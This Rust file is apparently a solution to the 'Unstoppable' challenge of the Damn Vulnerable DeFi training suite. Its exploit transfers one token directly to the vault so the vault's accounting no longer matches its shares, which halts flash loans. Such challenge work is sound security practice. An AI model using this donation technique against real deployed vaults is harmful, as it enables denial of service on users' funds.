//! Damn Vulnerable DeFi — Unstoppable.
//!
//! Make the vault stop offering flash loans.

use ctf::Actor;
use ctf::ethereum::damn_vulnerable_defi::unstoppable::*;

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let vault = UnstoppableVault::new(target.address, provider.clone());
        let token =
            DamnValuableToken::new(vault.asset().call().await?, provider);

        // Tokens that arrive without a deposit break the vault's accounting:
        // its assets no longer match what the shares are worth.
        token
            .transfer(target.address, ctf::to_ether(1))
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
